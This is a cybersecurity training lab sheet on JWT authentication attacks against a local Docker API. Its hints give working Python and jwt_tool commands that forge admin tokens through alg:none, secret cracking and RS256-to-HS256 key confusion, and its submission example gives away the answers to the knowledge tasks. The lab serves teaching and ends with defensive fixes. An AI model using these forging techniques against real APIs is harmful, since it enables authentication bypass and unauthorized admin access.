# Lab 18: JWT & API Authentication Attacks (bonus)

**Roadmap:** Phase 3 web / Phase 4 identity · **Time:** 3–5 hours · **Points:** 14

> **Bonus lab** (beyond the 24-month plan). JSON Web Tokens are how most modern APIs do authentication — and
> they're a rich source of auth-bypass bugs. This lab is three classic JWT attacks (`alg:none`, weak-secret
> cracking, RS256→HS256 key confusion) plus the most important concept: **a JWT is signed, not encrypted.**
> It pairs with the ERPNext/API pentest (Lab 08) and the OWASP API Top 10.

## Scenario
The **Northwind API Gateway** issues JWTs to authenticated users and gates three admin endpoints behind them —
`/v1/admin`, `/v2/admin`, `/v3/admin`. Each one **verifies the token differently**, and each verification is
broken in a different, real-world way. You start as a low-privileged `user`; your goal is to forge an `admin`
token three different ways, and to prove you understand what's actually inside a JWT.

## Start the lab
```powershell
cd "C:\Users\S I N O\Downloads\ciber security labs\labs\lab18-jwt"
docker compose up -d --build
```
- API: **http://localhost:8093** (browse `/` for the endpoint list)
- Work from the attacker box (has `jwt_tool`, Python + PyJWT, a wordlist):
  ```powershell
  docker exec -it lab18-attacker bash
  ```
  From there the API is **http://api**. Log in to get your starter token:
  ```bash
  curl -s -X POST http://api/login -H 'Content-Type: application/json' \
       -d '{"username":"analyst","password":"Password123"}'
  ```

## Read first (about 1 hour)
1. JWT attacks, hands-on (covers all three): https://portswigger.net/web-security/jwt
2. Decode/inspect any token in your browser: https://jwt.io
3. `jwt_tool` — the Swiss-army knife (cracking, tampering, exploits): https://github.com/ticarpi/jwt_tool/wiki
4. OWASP API Top 10 — API2:2023 Broken Authentication: https://owasp.org/API-Security/editions/2023/en/0xa2-broken-authentication/

## How a JWT works (30-second version)
`header.payload.signature`, each part Base64URL-encoded. The header names the algorithm (`alg`); the payload
holds claims like `{"role":"user"}`; the signature is over `header.payload` with a key. **The payload is only
encoded, not encrypted** — anyone can read it. Security depends entirely on the server verifying the signature
*correctly*. These three endpoints don't.

---

## Tasks (14 pts)
Each `/vN/admin` returns its flag only when you present a token it accepts **with `role=admin`**.

| # | Task | Technique | Pts |
|---|------|-----------|-----|
| 1 | **`/v1/admin`** accepts the `none` algorithm. Forge an **unsigned** admin token. | `alg:none` | 3 |
| 2 | **`/v2/admin`** uses HS256 with a **weak secret**. Crack it, then sign an admin token. | secret cracking | 3 |
| 3 | **`/v3/admin`** is an RS256 app that also accepts HS256. Perform **key confusion**: sign an admin token with HS256 using the server's **public key** as the secret. | RS256→HS256 | 4 |
| 4 | Your login token carries a hidden claim. **Read it** (no key needed). | JWT ≠ encryption | 2 |
| 5 | **Knowledge:** OWASP API Top 10 **2023** category ID for broken authentication. | — | 1 |
| 6 | **Knowledge:** the **CWE id** for a signature that isn't properly verified (the alg-confusion class). | — | 1 |

### Hints
<details><summary>Task 1 — alg:none</summary>Set the header to <code>{"alg":"none"}</code>, payload to <code>{"role":"admin"}</code>, and leave the signature empty. In Python:
<pre>import jwt; t=jwt.encode({"role":"admin"},"",algorithm="none")
import requests; print(requests.get("http://api/v1/admin",headers={"Authorization":f"Bearer {t}"}).json())</pre>
Or with jwt_tool: <code>jwt_tool &lt;token&gt; -X a</code>.</details>
<details><summary>Task 2 — crack the secret</summary><code>jwt_tool &lt;your_login_token&gt; -C -d /opt/wordlist.txt</code> → it prints the key. Then forge:
<pre>import jwt; t=jwt.encode({"role":"admin"},"&lt;cracked&gt;",algorithm="HS256")</pre>
and send it to <code>/v2/admin</code>.</details>
<details><summary>Task 3 — key confusion</summary>Fetch the public key: <code>curl http://api/v3/pubkey</code>. Sign an HS256 token using that PEM as the HMAC secret. Modern PyJWT <b>blocks</b> this on <code>encode()</code>, so forge it by hand:
<pre>import base64,json,hmac,hashlib,requests
pub=requests.get("http://api/v3/pubkey").text
b=lambda x: base64.urlsafe_b64encode(x).rstrip(b"=")
h=b(json.dumps({"alg":"HS256","typ":"JWT"}).encode()); p=b(json.dumps({"role":"admin"}).encode())
sig=b(hmac.new(pub.encode(), h+b"."+p, hashlib.sha256).digest())
tok=(h+b"."+p+b"."+sig).decode()
print(requests.get("http://api/v3/admin",headers={"Authorization":f"Bearer {tok}"}).json())</pre>
Or: <code>jwt_tool &lt;token&gt; -X k -pk public.pem</code> (save the pubkey to public.pem first).</details>
<details><summary>Task 4 — read the hidden claim</summary>The middle segment of the login token is Base64URL JSON — decode it (or paste the token into jwt.io):
<pre>python3 -c "import base64,json,sys; s=sys.argv[1].split('.')[1]; s+='='*(-len(s)%4); print(json.loads(base64.urlsafe_b64decode(s)))" &lt;token&gt;</pre></details>

---

## Submitting
In chat: `lab 18 task 1: FLAG{jwt_alg_none_...}`, `lab 18 task 5: API2`, `lab 18 task 6: CWE-347`, etc.

## Write it up
In `lab18-jwt/report.md`, write a **JWT security assessment**: each broken verifier, the forged token you sent,
the impact (authentication bypass → admin), and the fixes — **pin the algorithm** server-side (never trust the
token's `alg`; reject `none`), use a **strong random secret** for HMAC (or asymmetric keys), **don't mix HS/RS**
in one verifier, always check `exp`, and **never put secrets in a JWT** (it's readable). Map to OWASP
**API2:2023 Broken Authentication** and **CWE-347**.

## Reset (new flags)
```powershell
docker compose down; docker compose up -d --build
```
